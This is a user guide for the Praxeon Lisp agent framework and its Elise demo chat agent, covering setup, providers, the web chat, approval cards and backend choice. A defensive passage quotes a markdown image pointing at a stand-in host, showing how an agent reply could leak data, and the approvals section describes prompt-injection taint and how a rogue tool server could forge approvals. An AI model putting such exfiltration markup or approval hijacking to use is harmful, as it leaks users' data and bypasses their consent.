# Praxeon User Guide

How to get Praxeon running and talk to **Elise**, the reflective-companion demo
agent — plus configuring a provider, inspecting agents with the studio, and
troubleshooting.

> Elise is a demonstration of the Praxeon actor model, **not** a therapist and
> not a substitute for professional care. She includes a lightweight guardrail
> that surfaces crisis resources.

## Quick start (fresh machine)

Praxeon is one of six core frameworks in the [Ouranos monorepo](../../README.md) —
plus `hermes`, a satellite leaf-lib for external integrations (email/SMS, later
payments) — and you build the whole tree once, not this directory alone. After
installing **SBCL** and **Quicklisp**, from a clone of the monorepo run the repo-root
bootstrap:

```sh
git clone https://github.com/codelisperer/ouranos.git
cd ouranos
sbcl --dynamic-space-size 4096 --script bootstrap.lisp   # → bin/cons
```

`bootstrap.lisp` points ASDF at the whole tree (writing a source-registry drop-in),
so every REPL finds the frameworks with no symlinking. Then edit `.env` with a
provider key (§1) and jump to [Talk to Elise](#4-talk-to-elise). The sections below
explain each piece for when you want to set things up by hand or need to troubleshoot.

(The framework-local `scripts/setup.sh` still works as an **interim** convenience —
it checks that Coalton is at the commit in the monorepo's `coalton.pin`, seeds `.env`,
and with `--test` compiles + runs the suite — but discovery now comes from the bootstrap
drop-in, not a `local-projects` symlink. It does not install Coalton: the monorepo's
`scripts/setup.sh` or `scripts/setup.ps1` checks out the pinned commit.)

## Prerequisites

- **SBCL** + **Quicklisp**.
- **libuv**, for the web server. `praxeon/elise` serves on `hyperion/server-uv`, which
  needs the libuv the Ouranos tree builds (`sbcl --script scripts/build-libuv.lisp`;
  `scripts/setup.sh` runs it). No praxeon system declares Woo or Hunchentoot since #373, so
  `libev` is not needed unless your app adds `clack-handler-woo` itself.
- **Coalton** — a local git checkout at `~/common-lisp/coalton/` (ASDF finds it
  on its default source-registry). Praxeon's typed core is written in Coalton.
- Dependencies (pulled by Quicklisp): `alexandria`, `dexador`, `com.inuoe.jzon`,
  `fiveam`, plus the web layer's `clack`, `quri`, `spinneret`. The HTTP server is the app's
  choice: `praxeon/elise` declares `hyperion/server-uv`.
- An **LLM provider**: an Anthropic API key with credits, an OpenRouter key, a key for
  Meta's Model API, or a local model server. The default local server is llama.cpp's
  `llama-server` (the `llama-cpp` backend). Ollama and LM Studio also work, but use them for
  development only; "Which local runtime to use" in §8 says why.
- **Optional**: a **Tavily** API key (`TAVILY_API_KEY`) to give agents web search.

> If loading fails with `Bug in readtable iterators or concurrent access?`, that's
> a dependency/toolchain issue, not Praxeon — see [Troubleshooting](#troubleshooting).

## 1. Configure a provider (`.env`)

Praxeon reads `PRAXEON_LLM_*` from the environment. The convenient way is a
project-local, git-ignored `.env`. Copy the template and edit it:

```sh
cp .env.example .env
```

Minimum to talk to Elise via **Anthropic**:

```sh
PRAXEON_LLM_IMPL=anthropic
PRAXEON_ANTHROPIC_MODEL=claude-sonnet-5-5      # or claude-opus-5-5
PRAXEON_ANTHROPIC_API_KEY=sk-ant-...
```

…or via **OpenRouter** (cheap, tool-capable):

```sh
PRAXEON_LLM_IMPL=openrouter
PRAXEON_OPENROUTER_MODEL=openai/gpt-4o-mini
PRAXEON_OPENROUTER_API_KEY=sk-or-...
```

Notes:

- Impls: `anthropic`, `openai`, `ollama`, `llama-cpp`, `openrouter`, `meta`, `openai-responses`.
- `openai`, `ollama`, `llama-cpp` and `openrouter` have no default model (#1455). Name one in
  `PRAXEON_<IMPL>_MODEL` or `PRAXEON_LLM_MODEL`. Without one, making the provider signals
  `praxeon/conditions:missing-provider-setting`, which lists the variables that would supply
  it. Before #1455 they defaulted to `qwen2.5`.
- `openai` is any OpenAI-compatible server, vLLM included, and has no default base URL: set
  `PRAXEON_OPENAI_BASE_URL` or `PRAXEON_LLM_BASE_URL`. Before #1455 it defaulted to Ollama's
  `http://localhost:11434/v1`. `ollama` still defaults to that address, and `llama-cpp` to
  llama-server's `http://127.0.0.1:8080/v1`; see "A local llama.cpp server" in §8.
- `openai-responses` is OpenAI's Responses API (`/v1/responses`), as the class
  `praxeon/llm:openai-responses` (#1373). OpenAI's GPT-6 models refuse function tools on Chat
  Completions, which `openai` uses, so an agent with tools on those models needs this one. Its
  variables are `PRAXEON_OPENAI_RESPONSES_API_KEY` (required), `PRAXEON_OPENAI_RESPONSES_MODEL`
  (default `gpt-6.2-astra`), `PRAXEON_OPENAI_RESPONSES_BASE_URL` (default
  `https://api.openai.com/v1`), `PRAXEON_OPENAI_RESPONSES_EXTRA_BODY` and
  `PRAXEON_OPENAI_RESPONSES_REASONING_EFFORT`. `PRAXEON_OPENAI_*` is not read, so an app that
  uses both of OpenAI's APIs sets the key under both prefixes. See "OpenAI's Responses API" in §8.
- `meta` is Meta's Model API (Muse Wonder). Its variables are `PRAXEON_META_API_KEY`
  (required), `PRAXEON_META_MODEL` (default `muse-wonder-1.0`) and `PRAXEON_META_BASE_URL`
  (default `https://api.meta.ai/v1`). Meta's API accepts only `tool_choice: "auto"`, so on
  `meta` a forced tool choice passed to `complete` signals
  `praxeon/conditions:tool-choice-unsupported` before any request is sent. `generate-structured`
  still works on `meta`: it sends the spec's schema as `response_format` (`json_schema`) and
  reads the JSON object in the reply's text, with the same validation, conditions and restarts
  as the tool-call path. On `meta`, a recursive schema is refused with
  `praxeon/llm:unsendable-schema` before anything is sent, because Meta returns HTTP 400 for one. Its models reason before they
  answer, and the reasoning counts against `max_tokens`.
- On `anthropic`, Claude Opus 5.5, Claude Sonnet 5.5, Claude Fable 5.1 and 5.2 and Claude Mythos
  5.1 and 5.2 refuse a forced tool choice with HTTP 400, as Anthropic documents (#1370). For
  these models, the ids in `praxeon/llm::+anthropic-no-forced-tool-choice-models+`, matched by
  prefix:
  - `supports-tool-choice-p` is false, so a forced choice passed to `complete` signals
    `praxeon/conditions:tool-choice-unsupported` before anything is sent.
  - `honours-tool-choice-none-p` stays true, because `:none` is still accepted.
  - `generate-structured` sends the spec's schema as `output_config.format`, Anthropic's
    structured outputs, and reads the JSON object in the reply's text. Validation, conditions
    and restarts are the same as on the tool-call path.
  - Anthropic refuses some schema keywords there, so the schema sent is a copy:
    `minimum`, `maximum`, `multipleOf`, `minLength`, `maxLength`, `maxItems`, `uniqueItems` and
    a `minItems` above 1 are moved into the field's description, and an object with
    `properties` gets `additionalProperties: false`. The spec's own validators still check
    those constraints, as on the tool-call path, where Anthropic does not enforce them either.
  - A schema that cannot be sent that way is refused with `praxeon/llm:unsendable-schema`
    before anything is sent: a recursive one, `oneOf`, `not`, a `$ref` outside the schema, an
    object with no `properties` or with `patternProperties`, or `additionalProperties` other
    than false.

  Older models, such as Claude Sonnet 5 and Claude Opus 5, keep the forced tool call.
  An `output_config` the app sends through `:extra-body`, such as `effort`, is kept, and the
  format is added to it.
- Every var can be **shared** (`PRAXEON_LLM_MODEL`, `PRAXEON_LLM_API_KEY`, …) or
  **per-provider** (`PRAXEON_<IMPL>_MODEL`, `PRAXEON_<IMPL>_API_KEY`, …). The
  per-provider form wins, so you can keep several providers configured and switch
  by changing **only** `PRAXEON_LLM_IMPL`.
- The shared `PRAXEON_LLM_*` settings apply only to the provider `PRAXEON_LLM_IMPL`
  names. Any other provider (for example one a role selects, §8) takes its settings
  from its role's or its own variables.
- Embeddings are configured separately, with their own variables (§8, "Embeddings").
- Inline `# comments` after a value are fine.
- `.env` is git-ignored — **never commit real keys.**

## 2. Make Praxeon loadable (one-time)

System discovery is automatic: `bootstrap.lisp` writes an ASDF `(:tree)` drop-in at
`~/.config/common-lisp/source-registry.conf.d/50-ouranos.conf` covering the whole
tree — the six core frameworks plus `hermes`. No symlinking into
`~/quicklisp/local-projects`, no `asdf:*central-registry*`. Run the repo-root bootstrap once (Quick start above) and
`:praxeon` loads from **any** REPL, in **any** directory.

## 3. Start a REPL and load Praxeon

```sh
rlwrap sbcl --dynamic-space-size 4096   # rlwrap = history/line-editing; plain `sbcl` works too
```

The `--dynamic-space-size 4096` matters on the **first** load: compiling Coalton
from source is memory-hungry and can exhaust SBCL's 1 GB default heap
(`Heap exhausted, game over`). The repo-root `bootstrap.lisp`, the `cons`
targets, and `setup.sh` already pass this (via `PRAXEON_DYNAMIC_SPACE_SIZE`); pass it
yourself when starting SBCL by hand.

```lisp
(ql:quickload :praxeon/elise)   ; first load compiles Coalton (~30-60s; cached after)
```

If Quicklisp isn't wired into your `~/.sbclrc`, run `(load "~/quicklisp/setup.lisp")`
first. `make-elise` finds the project's `.env` automatically (resolved via ASDF),
so you can run from any working directory.

## 4. Talk to Elise

```lisp
(praxeon/elise:start)     ; interactive session
```

End the session with `:quit`, `exit`, `quit`, `bye`, `q`, or **Ctrl-D**.

Then just chat. Example:

```
you> I have had a busy week and feel a bit worn out.
Elise> It sounds like you've had a lot on your plate. What's been keeping you so busy?
```

## 5. Talk to Elise in a browser (web server)

Elise also runs as a small web app — an HTMX + Bulma chat page with live
progress — served by `praxeon/web`. The same agent, the same provider config
(`.env`), just a different surface. From a REPL:

```lisp
(ql:quickload :praxeon/elise)   ; first web load pulls Clack, Spinneret and hyperion/server-uv

(defparameter *h* (praxeon/elise:start-web))   ; non-blocking; returns the handler
```

`start-web` builds the real Elise (reading your provider from `.env`), starts the
server on a background thread, and hands back the Clack handler. Then open:

```
http://127.0.0.1:8080
```

Type a message and hit **Send**: your bubble appears immediately, the status line
under the chat shows `… thinking` (and `→ using <tool>` if a means fires) while
the turn runs, and Elise's reply appears when it's ready. Stop the server with:

```lisp
(praxeon/web:stop *h*)
```

Notes:

- **Keep the REPL alive** — the server runs in a background thread of that Lisp
  image; quitting the REPL stops it.
- **Port**: pass `:port` (e.g. `(praxeon/elise:start-web :port 9000)`); default 8080.
  (Port 5000 is a bad default on macOS — the AirPlay Receiver squats on it.)
- **Server backend** is chosen by `hyperion/server`: `praxeon/elise` declares
  `hyperion/server-uv`, so it runs on `:uv`. To run on Hunchentoot or Woo, add
  `clack-handler-hunchentoot` or `clack-handler-woo` to your own system's `:depends-on` and
  set `HYPERION_SERVER=hunchentoot` (or `woo`); see hyperion's user guide, "Choosing a
  server", for the order used when several are loaded and what happens when the one asked
  for is not.
- **Live progress uses HTMX polling by default, not SSE** — an intentional choice first
  driven by Woo's async model; see [`docs/wiki/Framework-Praxeon.md`](../../docs/wiki/Framework-Praxeon.md)
(the Studio / live-image section) for the rationale.
- **REST endpoint** — the same `POST /api/message` answers JSON for a program:
  ```sh
  curl -s localhost:8080/api/message \
       -H 'content-type: application/json' \
       -d '{"message":"I feel stuck"}'
  # -> {"reply":"…"}
  ```

**Or run it without a REPL** — the standalone binary serves the web app too (`cons`
runs the tasks from the framework's root `cons.lisp` build spec):

```sh
cons elise                 # build bin/elise (once)
bin/elise --server         # web app on http://127.0.0.1:8080
bin/elise --server --port 9000
bin/elise                  # (no flag) the interactive CLI, as before
```

For development without building, `cons serve` runs the web app straight from
source (equivalent to `(praxeon/elise:serve)`). The web page is Elise-specific —
its own **localized** title, intro disclaimer, and crisis-resources footer — built
by passing `:dictionary` + `:intro`/`:footer`/`:responder` to `praxeon/web:start`,
which is how any client app customizes the generic chat UI. The turn runs through
Elise's `respond`, so the **crisis guardrail applies in the browser exactly as in
the CLI**.

### Images and links in the agent's replies

The chat page renders the agent's replies as untrusted text (#1119). An image in a reply shows
as its alt text and is not fetched, and a link shows as its text, with no `href`. A reply can
repeat text the agent read somewhere else, such as a web page or a document, and a browser
fetches an image as soon as it is shown, without a click. A reply holding
`![x](https://elsewhere.example/?d=...)` would otherwise send that request from the reader's
machine. In a desktop webview, following a link replaces the app's own page with the linked one.

The user's own messages still render images and links. An app whose agent's replies are trusted
passes `:trusted-replies t` to `praxeon/web:start`, `serve-forever` or `make-app`. An app that
renders the bubbles itself passes the same options to `hyperion/markdown:render` through
`praxeon/chat-ui:assistant-bubble` and `user-bubble`: `:images` (`t` or `nil`) and `:links`
(`t` or `:text`). `assistant-bubble` defaults to `:images nil :links :text`, and `user-bubble`
to `:images t :links t`.

### The reply as it is written, and the Stop button

While a model call streams, the chat page shows the text the model has written so far in the
agent's bubble (#1339). Each page update, by poll or by the event stream, carries it as a
`#px-draft` element at the end of `#chat`, and deletes the previous one first. When the turn ends,
the finished reply is added as usual and the draft is removed. Nothing in the draft is saved: it
is not a transcript item, and a page loaded later shows only finished replies.

`make-app`, `start` and `serve-forever` take `:stream-text`. With `:auto`, the default, the draft
is shown only when the app gives no `:responder`. A responder can change the reply after the model
wrote it, as a crisis guardrail or a translator does, and then the draft would show text the
reader was never meant to see. Pass `t` to show it with a responder whose reply is the model's
text, or `nil` to never show it. An agent that checks its replies with a stage of its own shows no draft,
whatever this is ("Checks on replies", section 17).

While a turn runs, the composer shows a Stop button. It posts to `/api/cancel`, which cancels the
turn through `praxeon/actor:*turn-cancel*`: the provider's connection is closed, no reply is
published, and the transcript records the turn as ended with the outcome `:cancelled`, shown as
"Stopped.". A custom responder that calls `run-turn` is stopped the same way, because the app
binds `*turn-cancel*` around it. A responder that does its own model calls without `run-turn`
stops only when its code checks `praxeon/actor:turn-cancelled-p`, or gives
`praxeon/actor:on-cancel` the handle and a function that stops the work. A responder that calls
`praxeon/agent-backend:send-turn` is stopped as well. A message sent while another
turn runs waits for that turn and cannot be stopped until it starts. A JSON client posts to
`/api/cancel` with `Accept: application/json` and gets `{"cancelled": true}`, or `false` when no
turn was running. An app that renders its own page adds the button with
`(praxeon/chat-ui:composer :cancel-action "/api/cancel")`.

### Using the composer in an app's own page

An app that renders the chat parts in its own page uses `praxeon/chat-ui:composer` for the
message form (#1335). The form clears the box only after its post succeeds, so a message the app
refuses, for example with a 409 when a usage limit is reached, stays in the box for the writer.
The keywords, each defaulting to the form praxeon/web uses:

- `:action`, the route the form posts to, `/api/message` by default.
- `:label`, a visible label for the box; `:placeholder`, its placeholder text, `nil` for none;
  `:autofocus`, true unless `:disabled`; `:maxlength`, a limit on the message's length.
- `:hidden-fields`, a list of `(name . value)` strings sent with each message, such as
  `'(("project" . "p-7") ("doc" . "d-3"))`. The name `"message"` is refused, because it is the box.
- `:hx-target`, `:hx-swap` and `:hx-include`, the form's htmx attributes. `:hx-swap` is `"none"`
  by default, because praxeon/web's response has nothing to show. An app whose response is the
  rendered message passes, for example, `:hx-target "#log" :hx-swap "beforeend"`.
- `:cancel-action`, the route of the Stop button described above, with no button by default.

### Drawing the bubbles yourself

An app that wants different markup in a bubble, such as an avatar, a timestamp, sources under a
reply or buttons on a proposal, passes `:render-item` to `make-app`, `start` or `serve-forever`
(#1340). It is called with the agent's name and a copy of each transcript item, and returns the
item's HTML as a string, or `nil` to keep the default bubble:

```lisp
(praxeon/web:start
 :agent agent
 :render-item (lambda (agent-name item)
                (when (eq (getf item :kind) :assistant)
                  (format nil "<div class=\"my-reply\">~A</div>"
                          (praxeon/chat-ui:assistant-bubble agent-name (getf item :text))))))
```

The items are plists: `(:kind :user :turn n :text text)`, `(:kind :assistant :turn n :text text)`
and `(:kind :turn-ended :turn n :outcome outcome)`, with `:message` when the outcome is `:error` or `:halted`.
The page, the poll and the event stream all draw items through the renderer. The reply shown
while the model writes it is not an item and keeps the default bubble.

What the renderer returns goes into the page unescaped. A renderer that writes a message's text
into its own HTML escapes it first. One that calls `praxeon/chat-ui:assistant-bubble` passes
`:images` and `:links` itself, as described under "Images and links in the agent's replies",
because `:trusted-replies` applies only to the default bubbles.

### The chat as a JSON service, with no page

An app that builds its own front end, in another framework or on another server, passes
`:surface :service` to `make-app`, `start` or `serve-forever` (#1338). The server then serves no
page, and these routes on the same conversations, turn runner and authentication as the page:

- `POST /api/conversations` answers `{"id": ID, "cursor": N}`: the id of the request's
  conversation, created if it has none, and the index just past what its transcript holds so far.
  A request selects its conversation the way it does for the page: by its grant's principal, by
  `:conversation-key`, or the one shared conversation.
- `POST /api/conversations/ID/messages` with `{"message": "..."}` (or a form field `message`)
  starts the turn on its own thread and answers `202` at once with `{"cursor": N}`, the index just
  past the message.
- `GET /api/conversations/ID/events?after=N` answers the items from index `N` on:
  `{"items": [...], "cursor": N, "running": true|false, "draft": "..."|null}`. Each item has the
  keys of a transcript item: `kind` (`"user"`, `"assistant"` or `"turn-ended"`), `turn`, `text`,
  and on a `turn-ended` item `outcome` (`"ok"`, `"error"`, `"cancelled"` or `"halted"`) and, for an
  error or a halted turn, `message`.
  `draft` is the reply the model is writing, while it writes it. Poll again from the `cursor`
  the answer gave.
- With `html=1` as well, such as `?after=N&html=1`, each reply (`kind` `"assistant"`) also has
  `html`: its Markdown rendered as HTML, as the page renders replies (#1612). Raw HTML in it is
  escaped, an image is its alt text and a link is its text, unless the app was made with
  `:trusted-replies t`. The stream takes `?html=1` too. `praxeon/chat-ui:reply-html` is the function
  that renders it.
- `GET /api/conversations/ID/events` without `after`, on a server started with
  `:transport :sse`, is a Server-Sent Events stream of the same objects, from index 0 or from the
  `Last-Event-ID` a reconnecting client sends. Each event's id is its cursor. A server that polls
  answers this form with `400`.

An id that is not the request's conversation, for example one replaced after it was idle,
answers `404`, and the client calls `POST /api/conversations` again. With `:grant-verifier`,
every route needs the `Authorization: Session ID` header from `POST /embed/session`; a browser's
`EventSource`, which cannot send headers, opens the stream with `?ticket=` from
`POST /embed/stream-ticket`. `POST /api/message` (blocking, for JSON) and `POST /api/cancel`
are served on every surface, and so is `POST /api/retrieve` when the app passes `:retrieve`
("Search over HTTP" in section 12).

`:surface :both` serves the page and the service together; `:ui`, the default, serves only the
page. `:embed-origins` needs the page, so it is refused with `:service`. `serve-forever` reads
the surface from the command line unless it is given one: `--service` selects `:service`,
`--server` `:ui`, and both together `:both`; with neither, it is `:ui`. An app whose own command
line already uses `--service` or `--server` for something else passes `:surface` explicitly.

### Asking the user before a tool runs (`:approvals`)

A tool registered with `:confirm` (`docs/confirm.md`) is not run in the chat unless the app passes
`:approvals` to `praxeon/web:make-app` or `praxeon/assistant:make-assistant` (#1618). With it, the
call waits while the user whose conversation it is gets asked:

```lisp
(praxeon/assistant:make-assistant
 :approvals (lambda (user call)          ; or T, for a card with no words of the app's
              (if (always-allowed-p user (getf call :name))     ; the app's own records
                  :approve
                  (list :title "Publish this post?"
                        :choices '((:id "once" :label "Publish" :allow t)
                                   (:id "always" :label "Always publish" :allow t)
                                   (:id "no" :label "Don't publish" :allow nil)))))
 :on-approval (lambda (user call choice)
                (when (equal choice "always") (allow-always user (getf call :name))))
 ...)
```

`make-app` takes them with `:conversation-key` and `:surface :service`. What the front end sees:

- **The question** is an item in the conversation's events, so it is there again after a reload:
  `{"kind": "approval", "id": AID, "turn": N, "name": "publish", "title": ..., "text": ...,
  "arguments": {...}, "arguments_text": "...", "estimate": {...}|null, "untrusted": true|false|"unknown",
  "choices": [{"id": "allow", "label": null, "allow": true}, ...], "expires_at": 1798560000}`.
  `title`, `text` and the labels are `null` when the app gave none, and the front end uses its own.
- **The answer** is `POST .../conversations/CID/approvals/AID` with `{"answer": CHOICE-ID}`.

  | Status | Meaning |
  |---|---|
  | 200 | Recorded. |
  | 409 | Already decided, by an earlier answer, Stop or the time limit. The body says how: `allowed`, `choice`, `reason`. |
  | 400 | Not one of the choices. The question stays open. |
  | 404 | This user's conversation has no such question. |
- **How it was decided** is another item: `{"kind": "approval-answered", "id": AID, "turn": N,
  "allowed": true|false, "choice": "once"|null, "reason": "user"|"timeout"|"stopped"|"closed"}`.

Only a yes runs the call. It is declined when nobody answers in `:approval-seconds` (120 by default),
when the user stops the turn, when the turn ends, and when one of the app's functions signals an
error. `praxeon/assistant`'s `close-user-sessions` and `close-backend-sessions` decline what is being
asked too, and the running turn can ask nothing more. A message that was already sent and waits for
that turn to end starts a turn of its own afterwards, which can ask again. So an app that signs a user
out also refuses their requests first, for example by returning NIL from `:conversation-key`, and then
no answer from them is accepted. The assistant's `:turn-seconds` does not limit
these turns, because it is for turns on a CLI backend, so a turn can last as long as its questions wait.

A message must be sent with `POST .../conversations/CID/messages`. `POST /api/message` as JSON, which
waits for the reply, gets 400 while `:approvals` is on. Such a request would hold a server thread for
as long as the user takes to answer, and a few of them would hold every thread, so that no answer or
Stop could be received.

What a front end of your own must do:

- Show `arguments_text`, and show all of it. If it is too long for the card, say how much is hidden
  and let the user open the rest before answering. The model wrote these arguments.
- Use `arguments_text` rather than `arguments`: characters that are invisible, or that reorder the
  text around them, are written there as escapes such as `\u202e`.
- Put every one of these strings into the page as text, not as HTML.
- Take an answer only once the question has been in view, in the same place and with nothing over it,
  for about a second. Two questions can follow each other, and the second click of a double click would
  answer the second one. So would the second click on the Close button of a dialog.
- When `untrusted` is true, warn that the assistant has read content from outside the conversation.
  When it is `"unknown"`, warn that it may have. Only a call from a CLI backend has `"unknown"`.

`untrusted` covers the whole conversation: it is true when a tool has returned such content in any turn
so far, because the model still sees it. When `:make-agent` gives the agent an earlier history, of any
kind, praxeon knows only what the app recorded, so `untrusted` is true unless the agent was made with
`:conversation-taint :clean`. An app whose conversations start with a greeting of its own passes
`:clean` with it. An agent that this one can delegate to (`register-agent-as-means`) counts as well:
its history, and what it has read. Store `(praxeon/actor:agent-conversation-taint agent)` beside the
transcript after each turn, and pass it to `make-agent` with the history.

The function given as `:approvals` gets the call as `:on-hold` does (`docs/confirm.md`). The call's
`:untrusted` is about what counts under the agent's `:taint-scope`, and is not the card's `untrusted`.

Whether a call is refused outright is a separate matter, and depends on the agent's `:taint-scope`. A
tool with `:confirm` is refused after untrusted content unless it was registered with
`:requires-user-intent nil` (`docs/confirm.md`). With the default scope, `:turn`, that is content read
in the same turn only, and a call in the next turn is asked about with `untrusted` true. Make the agent
with `:taint-scope :conversation` to refuse it in later turns as well, which we recommend for tools
that spend money or change something outside the app.

The arguments stay in the transcript, so an app that stores transcripts stores them as well.

#### On a CLI backend (Claude Code, Codex)

Claude Code starts the tool servers in `:session-options`'s `:mcp-servers` itself; for Codex, praxeon
starts them. A server made with `praxeon/mcp-server` asks in the chat when its `:on-hold` is
`(praxeon/mcp-server:ask-the-app)`:

```lisp
(praxeon/mcp-server:make-server
 agent :only '("publish")                      ; the agent whose means are the server's tools
 :on-hold (praxeon/mcp-server:ask-the-app)
 :principal "chat")                            ; any name: the app that asks uses its own user
```

The app gives the assistant `:approvals`, and nothing else is needed. The user sees the same card, and
the same rules decide. What is particular to these turns:

- **Register the tool with `:requires-user-intent nil`** as well as `:confirm` when the server also has
  tools that read content from outside. Otherwise the server refuses the call once such a tool has
  run in the session, and the user is not asked (`docs/confirm.md`).
- **Name the tool in `:allowed-tools`** of `:session-options`, as for any tool on a CLI backend. The CLI
  then calls it without a question of its own, and the card is the only one.
- **`untrusted` is `true` or `"unknown"`, never `false`.** praxeon does not see what else the CLI has
  read, for example with its own web search.
- **The call has `:vendor`**, for `:approvals` and `:on-approval`:
  `praxeon/agent-backend:backend-vendor` of the session's backend. In a turn of praxeon's own loop there
  is no `:vendor`, so `(getf call :vendor)` is `NIL`.
- **Time limits.** `expires_at` is the earlier of `:approval-seconds` and what is left of the turn's
  `:turn-seconds`, and the card closes when the turn ends. On Codex, praxeon also stops waiting for a
  tool after `praxeon/agent-backend/codex:*tool-seconds*`, 600 by default. Claude Code's documentation says that it
  stops waiting for a stdio server after 30 minutes without an answer, unless
  `CLAUDE_CODE_MCP_TOOL_IDLE_TIMEOUT`, `MCP_TOOL_TIMEOUT` or the server's `timeout` says otherwise; we
  have not measured it. Keep `:approval-seconds` below these. The server does not see that the CLI has
  stopped waiting. A yes that comes later in the same turn runs a call that the model was told had failed.
- **`:on-approval` records the answer, not that the tool ran.** If the server ends just before the user
  answers, `:on-approval` can be told of a yes, and the chat shows it, while nothing runs. Record what a
  tool did in the tool.

How the server finds the app: for each session, the assistant writes a small file that only this user
of the machine can open, and sets `PRAXEON_APPROVALS` in the environment of every server in
`:mcp-servers` to its path. The file holds a port of 127.0.0.1 and two secrets for that session. Closing
the session deletes the file and ends its secrets. If the file cannot be made so that only this user can
open it, the app logs a warning, the variable is set to the empty string, and the server's `:confirm`
calls are declined. `ask-the-app` reads the file once, when it is called, so call it when the server
starts and not when its image is built. A server that starts
another server, or that passes calls on to the app by a way of its own, gives the path to `ask-the-app`
as its argument.

What this does not protect against:

- **Every server in `:mcp-servers` must be one you trust.** Each gets the path. It can show the user a
  question, and it can change the file so that another server that starts later asks it instead of the
  app, and gets a yes that the user never gave.
- **Any other program that runs as the same user of the machine can do the same.** So do not give the CLI
  a tool that writes files outside its project, or one that runs any command.
- **On a machine that several people use, another user can keep the questions from being asked,** by
  opening many connections to the port. Those calls are declined. That user cannot see or answer a
  question.

### Several chats on one origin, each under its own path (`:prefix`)

`make-app` takes `:prefix`, a path such as `"/assistant/helper"`, and the app then answers only
under it: the page at the prefix, `POST /assistant/helper/api/message`, the vendored assets at the
prefix followed by their usual path, and so on. A request outside the prefix gets 404, and every
URL the page, its polls and streams, and the embed loader write starts with the prefix (#1544).
The default, `""`, is the app as before. The host app sends each prefix's requests to the app made
for it, so several chats, one per persona for example, can share the host's origin.

Each app keeps its own conversations, sessions and stream tickets, so a session or ticket from one
is refused by the others, and Stop in one stops only its own turn. A prefix starts with `/`, does
not end with one, and its segments are letters, digits, `-`, `_` and `.`. `:dev` is refused with a
prefix, because the hot-reload poller reads `/api/reload-epoch` and `/api/dev-error`, outside it.
`start` and `serve-forever` do not take `:prefix`: they serve one app on its own server. With a
`:dictionary`, the `lang` cookie a `?lang=` link sets has the prefix as its `Path`, so a language
chosen in one app does not change the host's or another app's.

An app under a prefix is usually shown in an iframe on the host's pages, and `hyperion/server`
forbids framing by default. So its responses tell the browser that pages of the same origin may
frame it and no other site's (`X-Frame-Options: SAMEORIGIN`, `frame-ancestors 'self'`), unless a
response sets either header itself. A host that sets its own `Content-Security-Policy` or
`X-Frame-Options` on every response must allow `frame-ancestors 'self'` under the prefix.

With a prefix or without, a request that writes (not GET, HEAD or OPTIONS) from a page of another
origin is refused with 403, unless it carries an `Authorization: Grant` or `Authorization: Session`
credential, as the embed surface sends. The browser sends the app's cookies with a form any site
posts, so without this another site could start or stop a turn in the user's conversation.

### One setting for the agent backend (`praxeon/agent-backend/choice`)

An app can run its agent on the user's own Claude Code or Codex subscription, on an API key, or on a
model on the user's machine, and change between them with one setting. The code that opens a session
and sends a turn is the same for all of them.

```lisp
(let* ((backend (praxeon/agent-backend/choice:choose-backend))   ; reads PRAXEON_AGENT_BACKEND
       (session (praxeon/agent-backend:open-session backend :append-system-prompt "Be brief.")))
  (unwind-protect
       (praxeon/agent-backend:turn-result-text
        (praxeon/agent-backend:send-turn session "What is a fasl?"))
    (praxeon/agent-backend:close-session session)))
```

| `PRAXEON_AGENT_BACKEND` | The agent runs on |
|---|---|
| `subscription:claude` | the Claude Code CLI, on the user's own sign-in |
| `subscription:codex` | the Codex CLI, on the user's own ChatGPT sign-in |
| `api-key:claude` | the Claude Code CLI, on the key the app passes in `:api-keys` |
| `local:llama-cpp` | a model `llama-server` runs on this machine |
| `auto`, or not set | the first subscription that is signed in, then an API key |

`choose-backend` signals a condition instead of deciding for the user when the backend the setting
names is not set up (`backend-setup-required`), when it would change to another vendor
(`vendor-change-consent-required`), and when it would start per-token billing
(`billing-consent-required`). `detection-summary` says the same in a sentence an app can show.

`praxeon/examples/any-backend` is a terminal chat written this way. It asks the user before an API
key is billed and before another vendor is used:

```lisp
(asdf:load-system "praxeon/examples/any-backend")
(praxeon/examples/any-backend:chat)   ; an empty line ends it
```

**To let the user choose a model from a list**, call `praxeon/llm:list-models` with the backend, or
with a provider. `praxeon/agent-backend` exports it too. It runs no model and costs nothing.

```lisp
(let ((models (praxeon/llm:list-models backend)))
  (if (eq models :unknown)
      nil                                  ; this backend cannot say, so show no list
      (loop for m in models
            collect (list (praxeon/llm:model-choice-id m)          ; what to pass as :model
                          (praxeon/llm:model-choice-label m)       ; what to show
                          (praxeon/llm:model-choice-default-p m)))))
```

- **The list is what is offered, not what this user may use.** A plan can refuse a model that is in it.
  The turn then fails with `backend-turn-failed` and the reason `:model-refused`, so show that and let
  the user choose another. A provider signals `provider-request-failed`, whose status is usually 404.
- **Asking a CLI starts it, which can take a few seconds.** The backend object keeps the answer for
  `praxeon/agent-backend:*model-list-seconds*` (300), so keep the object too, and do not ask on a
  thread the user is waiting on. Claude Code and Codex answer with a different list when the user is
  signed out. After a sign-in, pass `:refresh t`.
- **A provider can be asked before a model is chosen:** make it with `:model nil`. The local backend
  lists what `llama-server` has without `PRAXEON_LLAMA_CPP_MODEL`.
- **What each one asks:** Anthropic's `/v1/models`, an OpenAI-compatible server's `/models`, and
  Ollama's `/api/tags`, the models on its disk. A model the service marks as unable to answer in text is
  left out. OpenAI's own list does not say, so it includes embedding and speech models.
- **The empty list** means that the service has no model, such as an Ollama with nothing pulled.
- **A failure is signalled**, such as `backend-not-installed` or `provider-request-failed`. While
  `PRAXEON_OFFLINE` is on, no CLI is started and `backend-offline-refused` is signalled.

**A local model** uses the `llama-cpp` provider's settings: `PRAXEON_LLAMA_CPP_MODEL`,
`PRAXEON_LLAMA_CPP_BASE_URL` and `PRAXEON_LLAMA_CPP_API_KEY` (see "A local llama.cpp server" in §8).

- Its address must be on this machine. Any other address is refused. Praxeon cannot tell when a
  program that listens on this machine passes the requests on to another one, as a tunnel does.
- `auto` never chooses it, and `choose-backend` never falls back to it. In a list of backends given
  to `praxeon/assistant`, moving to it or from it needs the user's consent to a change of vendor, with
  one exception: the list's first backend needs none, because the app chose it. So when the first one
  is a vendor's and is ready again, the user's next session runs on it, and nothing is asked. The
  local model is not billed, so moving to it needs no consent to billing.
- Praxeon runs the agent's loop itself, for at most `praxeon/agent-backend/local:*max-turns*` model
  calls a turn (20) unless `open-session` is given `:max-turns`.
- `open-session` refuses `:json-schema`, `:resume` and a name in `:allowed-tools` that is no tool of
  the session's MCP servers, with `backend-option-unsupported`.
- After a turn that failed or was cancelled, the conversation keeps the user's message and any tool
  results, with a note that the turn had no answer.
